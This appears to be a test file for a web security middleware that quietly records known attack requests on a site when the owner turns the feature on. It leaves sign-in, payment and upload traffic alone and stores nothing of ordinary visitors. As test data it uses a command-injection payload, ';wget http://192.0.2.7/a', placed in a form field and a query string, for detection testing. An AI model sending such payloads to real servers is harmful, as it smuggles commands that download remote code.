// Known attacks on pages that are really there: kept only where the owner has switched it on,
// and neither the visitor nor the site can tell.
import { test } from "node:test";
import assert from "node:assert/strict";
import { forget, withLabyrinth } from "../../src/index.js";
import { applySite, lookedSites, normalizeSites } from "../../src/sites-list.js";
import { NEVER, cleanNever, isAttack, isLeftAlone, isPlainText } from "../../src/standing.js";
import { forgetPayloads, readPayloads } from "../../src/payloads.js";
import { saidOf } from "../../src/people.js";
import { dropOld, vaultOf } from "../../src/vault.js";
import { d1, vaultFor } from "./vault-world.mjs";

const ATTACK = "x=;wget http://192.0.2.7/a";
const LOOKED = [{ host: "shop.example", name: "Shop", look: true }];
async function world({ sites = LOOKED, ...more } = {}) {
  forget();
  forgetPayloads();
  const vault = await vaultFor();
  const misses = [];
  const hits = [];
  const doc = { v: 1, sites };
  const kv = { get: async (name) => (name === "labyrinth/sites" ? doc : null), put: async () => {} };
  return { vault, misses, hits, env: { LABYRINTH_VAULT: vault.binding, LABYRINTH_DB: d1(), LABYRINTH_KV: kv, LABYRINTH_MISS_AE: { writeDataPoint: (r) => misses.push(r) }, LABYRINTH_AE: { writeDataPoint: (r) => hits.push(r) }, LABYRINTH_DELAY_MS: "1", LABYRINTH_MIN_DELAY_MS: "1", LABYRINTH_MAX_DELAY_MS: "1", ...more } };
}
const asked = (path, { body, headers = {}, method, host = "shop.example" } = {}) =>
  new Request(`https://${host}${path}`, { method: method || (body === undefined ? "GET" : "POST"), body, headers: { "cf-connecting-ip": "203.0.113.9", "user-agent": "curl/8", ...(body === undefined ? {} : { "content-type": "application/x-www-form-urlencoded", "content-length": String(Buffer.byteLength(body)) }), ...headers } });
async function visit(request, env, site = async (r) => new Response(`got ${(await r.text()).length}`, { headers: { "x-own": "1" } })) {
  const jobs = [];
  const res = await withLabyrinth({ fetch: async (r) => site(r) }).fetch(request, env, { waitUntil: (work) => jobs.push(work) });
  const out = { status: res.status, headers: [...res.headers], text: await res.text() };
  for (let i = 0; i < jobs.length; i++) await jobs[i];
  return out;
}

test("off until the owner switches it on, for that site alone", async () => {
  for (const sites of [[], [{ host: "shop.example", name: "Shop", showAll: true }], [{ host: "other.example", name: "", look: true }]]) {
    const { vault, env, misses } = await world({ sites });
    await visit(asked("/search", { body: ATTACK }), env);
    await visit(asked("/search?q=;wget+http://192.0.2.7/a"), env);
    assert.equal((await vault.raw()).length, 0);
    assert.equal(misses.length, 0);
  }
});

test("a known attack is kept, locked for the owner alone, and the site and the visitor notice nothing", async () => {
  const { vault, env, misses, hits } = await world();
  const res = await visit(asked("/search", { body: ATTACK }), env);
  assert.deepEqual(res, { status: 200, headers: [["content-type", "text/plain;charset=UTF-8"], ["x-own", "1"]], text: `got ${ATTACK.length}` });
  const [row] = await vault.raw();
  assert.match(row.text, /^POST \/search[^]*wget http:\/\/192\.0\.2\.7\/a$/);
  assert.equal(row.hot, false, "a real person might have sent it");
  const [copy] = await readPayloads(env);
  assert.deepEqual([copy.hot, Boolean(copy.read)], [0, false]);
  assert.equal(hits.length, 0);
  assert.equal(misses.length, 1);
  assert.equal(misses[0].blobs[12], "there");
  assert.equal(misses[0].doubles[2], copy.id);
  await visit(asked("/search?q=;wget+http://192.0.2.8/b"), env);
  assert.equal((await vault.raw()).length, 2, "in the address too");
});

test("with Show all its owner reads it, and on a made-up host anyway", async () => {
  const { vault, env } = await world({ sites: [{ ...LOOKED[0], showAll: true }] });
  await visit(asked("/search", { body: ATTACK }), env);
  assert.equal((await vault.raw())[0].hot, true);
  assert.equal(Boolean((await readPayloads(env))[0].read), true);
  const made = await world({ sites: [], LABYRINTH_COMPANY_HOSTS: "made.example" });
  await visit(asked("/login", { body: ATTACK, host: "made.example" }), made.env);
  for (const row of await made.vault.raw()) assert.equal(row.hot, true);
});

test("nothing is kept or written down of what people do there", async () => {
  const { vault, env, misses } = await world();
  const all = [
    asked("/contact", { body: "name=Jane&message=Hello,+is+the+shop+open?" }),
    asked("/contact", { body: "message=I+have+a+dog.%0D%0Acat+food+too%3F%0Aid+like+some" }),
    asked("/contact", { body: JSON.stringify({ text: "Select a table from the menu; we drop in at 8 & leave" }), headers: { "content-type": "application/json" } }),
    asked("/search?q=select+shoes&page=2"),
    asked("/"),
    asked("/act", { body: "[]", headers: { "next-action": "a".repeat(40), "content-type": "text/plain" } }),
  ];
  for (const one of all) await visit(one, env);
  assert.deepEqual([(await vault.raw()).length, misses.length], [0, 0]);
});

test("where people sign in or pay is left alone, and the owner can change that", async () => {
  const { vault, env } = await world();
  for (const path of ["/checkout", "/shop/cart/add", "/account/login.php", "/api/stripe-webhook", "/%63heckout", "/CHECKOUT/", "/check-out", "/userLogin", "/2fa", "/api/tokens", "/login;x=1"]) await visit(asked(path, { body: ATTACK }), env);
  assert.equal((await vault.raw()).length, 0);
  const own = await world({ sites: [{ ...LOOKED[0], never: ["/members"] }] });
  for (const path of ["/members", "/members/new", "/checkout", "/members-only"]) await visit(asked(path, { body: `${ATTACK}${path}` }), own.env);
  assert.deepEqual((await own.vault.raw()).map((row) => row.text.split(/\s/)[1]).sort(), ["/checkout", "/members-only"]);
  const none = await world({ sites: [{ ...LOOKED[0], never: [] }] });
  await visit(asked("/login", { body: ATTACK }), none.env);
  assert.equal((await none.vault.raw()).length, 1);
});

test("uploads, long ones and what a service signed are never read", async () => {
  const { vault, env } = await world();
  const never = (request) => {
    const clone = request.clone.bind(request);
    request.clone = () => {
      const copy = clone();
      copy.body.getReader = () => assert.fail("read");
      return copy;
    };
    return request;
  };
  for (const type of ["multipart/form-data; boundary=a", "application/octet-stream", "image/png"]) await visit(never(asked("/up", { body: ATTACK, headers: { "content-type": type } })), env);
  await visit(never(asked("/up", { body: ATTACK + "a".repeat(65536) })), env);
  await visit(never(asked("/up", { body: ATTACK, headers: { "stripe-signature": "t=1" } })), env);
  await visit(never(asked("/checkout", { body: ATTACK })), env);
  assert.equal((await vault.raw()).length, 0);
});

test("the answer waits for none of it, and an error in it is nobody's", async () => {
  const { env, misses } = await world();
  let asks = 0;
  const jobs = [];
  const stuck = { ...env, LABYRINTH_VAULT: { fetch: () => (asks++, new Promise(() => {})) } };
  const res = await withLabyrinth({ fetch: async () => new Response("fine") }).fetch(asked("/search", { body: ATTACK }), stuck, { waitUntil: (work) => jobs.push(work) });
  assert.equal(await res.text(), "fine");
  assert.ok(jobs.length > 0);
  await visit(asked("/search", { body: ATTACK }), { ...env, LABYRINTH_VAULT: { fetch: async () => Promise.reject(new Error("gone")) }, LABYRINTH_KV: { get: async () => Promise.reject(new Error("gone")) } }).then((out) => assert.equal(out.status, 200));
  assert.equal(misses.length, 0);
  assert.ok(asks <= 1);
});

test("the list, what is typed and what counts as an attack", () => {
  assert.deepEqual(cleanNever(" Checkout, /Members/x\n<b> pay pay"), ["checkout", "/members/x", "pay"]);
  assert.deepEqual(cleanNever(""), []);
  assert.equal(cleanNever(Array.from({ length: 200 }, (_, i) => `a${i}`)).length, 100);
  assert.deepEqual(cleanNever(NEVER), NEVER);
  assert.ok(isLeftAlone(NEVER, "/a/reset-password"));
  assert.ok(!isLeftAlone(NEVER, "/paypalette/ordering"));
  assert.ok(isLeftAlone(["/"], "/anything"));
  assert.ok(isPlainText("application/ld+json; charset=utf-8") && isPlainText(null) && !isPlainText("application/zip"));
  const bytes = (text) => new TextEncoder().encode(text);
  assert.ok(isAttack(bytes(`pad=${"a".repeat(40000)}&${ATTACK}`)), "after a lot of other text");
  assert.ok(!isAttack(bytes("a".repeat(40000))));
});

test("the switch on the Sites page: on with the list, off, and the careful side when two are one", () => {
  const { doc } = applySite({ v: 1, sites: [], gone: [] }, { do: "look", host: "shop.example", never: "login /pay" }, 1);
  assert.deepEqual([...lookedSites(doc)], [["shop.example", ["login", "/pay"]]]);
  const off = applySite(doc, { do: "nolook", host: "shop.example" }, 2).doc;
  assert.equal(lookedSites(off).size, 0);
  assert.deepEqual(off.sites[0].never, ["login", "/pay"], "the list is kept for the next time");
  const both = normalizeSites({ v: 1, sites: [{ host: "a.example", look: true, never: [] }, { host: "www.a.example", look: true }] });
  assert.deepEqual([...lookedSites(both)][0][1], NEVER);
  assert.equal(lookedSites(normalizeSites({ v: 1, sites: [{ host: "a.example", look: true }, { host: "www.a.example" }] })).size, 0);
});

test("a question that was only opened is no change", () => {
  const form = (more) => new URLSearchParams({ host: "shop.example", ...more });
  for (const act of ["showall", "minotaur", "calm"]) {
    assert.equal(saidOf("sites", form({ do: act })), "");
    assert.match(saidOf("sites", form({ do: act, sure: "1" })), /shop\.example/);
  }
  assert.match(saidOf("sites", form({ do: "look" })), /attacks on the pages of shop\.example kept/);
});

test("that the owner opened a row with the own key is known for as long as there is the row", async () => {
  const { vault, env } = await world();
  await visit(asked("/search", { body: ATTACK }), env);
  const db = await vaultOf(vault.env);
  const { id } = await db.prepare("SELECT id FROM rows").first();
  const now = Math.floor(Date.now() / 1000);
  for (const [what, of] of [["hot", id], ["hot", id + 1], ["opened", id]]) await db.prepare("INSERT INTO opened (at, what, id, who, ticket, told) VALUES (?, ?, ?, 'owner@example.com', '', 1)").bind(now - 500 * 86400, what, of).run();
  await dropOld(vault.env, now + 86400);
  const { results } = await db.prepare("SELECT what, id FROM opened").all();
  assert.deepEqual(results.map((r) => [r.what, r.id]), [["hot", id]]);
});
